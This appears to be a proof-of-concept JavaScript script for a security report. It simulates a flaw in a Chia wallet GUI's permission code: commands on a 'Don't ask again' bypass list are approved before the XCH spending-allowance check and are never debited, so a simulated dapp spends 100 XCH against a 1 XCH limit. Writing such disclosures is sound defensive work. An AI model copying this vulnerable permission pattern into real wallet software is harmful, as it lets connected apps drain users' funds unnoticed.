const BigNumber = require('bignumber.js');

// --- SIMULATED VULNERABLE LOGIC FROM packages/gui/src/electron/permissions/permissions.ts ---

const ZERO = new BigNumber(0);
const NOOP = () => {};

const allowDecision = (commit = NOOP) => ({ kind: 'allow', commit });
const promptDecision = (reason) => ({ kind: 'prompt', reason });

function makeCommit(topic, mojos, recordUsageFn) {
  let consumed = false;
  return () => {
    if (consumed) return;
    consumed = true;
    if (!mojos.isFinite() || mojos.isLessThanOrEqualTo(0)) return;
    recordUsageFn(topic, mojos);
  };
}

// Simplified version of resolveAllowanceCharge
function resolveAllowanceCharge(command, payload) {
  if (command === 'chia_wallet.send_transaction') {
    const amount = new BigNumber(payload.amount || 0);
    const fee = new BigNumber(payload.fee || 0);
    return amount.plus(fee);
  }
  return undefined;
}

// Simplified version of resolveAllowance
function resolveAllowance(pair, charge, recordUsageFn) {
  if (charge === 'unresolvable') return promptDecision('non-XCH spend needs confirmation');
  if (charge.isLessThanOrEqualTo(0)) return allowDecision();

  const allowance = new BigNumber(pair.grants.xchMojos || 0);
  const used = new BigNumber(pair.usedMojos || 0);

  if (used.plus(charge).isGreaterThan(allowance)) {
    return promptDecision('allowance exhausted');
  }

  return allowDecision(makeCommit(pair.topic, charge, recordUsageFn));
}

// THE VULNERABLE FUNCTION
async function resolvePermission(principal, command, payload, ctx, pair, recordUsageFn) {
  const wcCommand = ctx.wcCommand;

  // --- VULNERABILITY: bypass check happens BEFORE allowance check and uses NOOP commit ---
  if (pair.bypass.includes(wcCommand)) {
    return allowDecision(); // <--- BUG: Default NOOP commit used here!
  }

  const charge = resolveAllowanceCharge(command, payload);
  if (charge !== undefined) {
    return resolveAllowance(pair, charge, recordUsageFn);
  }

  return promptDecision('not in bypass list');
}

// --- PoC EXECUTION ---

async function runPoc() {
  console.log('--- Allowance Bypass PoC ---');

  const topic = 'poc-dapp';
  const wcCommand = 'chia_sendTransaction';
  const nsCommand = 'chia_wallet.send_transaction';

  let pair = {
    topic: topic,
    bypass: [],
    grants: { xchMojos: '1000000000000' }, // 1 XCH allowance
    usedMojos: '0'
  };

  const recordUsage = (t, mojos) => {
    pair.usedMojos = new BigNumber(pair.usedMojos).plus(mojos).toFixed(0);
  };

  console.log('Initial state:');
  console.log('  Allowance: 1 XCH');
  console.log('  Used:      ' + pair.usedMojos + ' mojos');

  // 1. Spend 0.6 XCH
  console.log('\n1. Dapp spends 0.6 XCH');
  let payload = { amount: '600000000000', fee: '0' };
  let decision = await resolvePermission({ kind: 'pair', topic }, nsCommand, payload, { wcCommand }, pair, recordUsage);

  console.log('  Decision: ' + decision.kind);
  if (decision.kind === 'allow') {
    decision.commit();
    console.log('  Used after spend: ' + pair.usedMojos + ' mojos');
  }

  // 2. Spend another 0.6 XCH (Total 1.2 XCH, exceeds 1.0 XCH allowance)
  console.log('\n2. Dapp tries to spend another 0.6 XCH');
  decision = await resolvePermission({ kind: 'pair', topic }, nsCommand, payload, { wcCommand }, pair, recordUsage);
  console.log('  Decision: ' + decision.kind + ' (Reason: ' + decision.reason + ')');

  // 3. User clicks "Don't ask again" (simulated by adding command to bypass)
  console.log('\n3. User approves transaction and checks "Don\'t ask again".');
  console.log('   (Simulating adding "' + wcCommand + '" to bypass list)');
  pair.bypass.push(wcCommand);

  // 4. Spend 100 XCH - Should be blocked by allowance, but it's bypassed!
  console.log('\n4. Dapp tries to spend 100 XCH (way over 1 XCH limit)');
  payload = { amount: '100000000000000', fee: '0' };
  decision = await resolvePermission({ kind: 'pair', topic }, nsCommand, payload, { wcCommand }, pair, recordUsage);

  console.log('  Decision: ' + decision.kind);
  if (decision.kind === 'allow') {
    const usedBefore = pair.usedMojos;
    decision.commit();
    console.log('  Used mojos was: ' + usedBefore);
    console.log('  Used mojos now: ' + pair.usedMojos);

    if (new BigNumber(pair.usedMojos).isEqualTo(usedBefore)) {
      console.log('\n[!] VULNERABILITY CONFIRMED:');
      console.log('    1. Dapp spent 100 XCH which is 100x its allowance.');
      console.log('    2. The spend was AUTO-ALLOWED because of the bypass list.');
      console.log('    3. The spend was NOT EVEN DEBITED from the allowance tracking!');
    }
  }
}

runPoc();
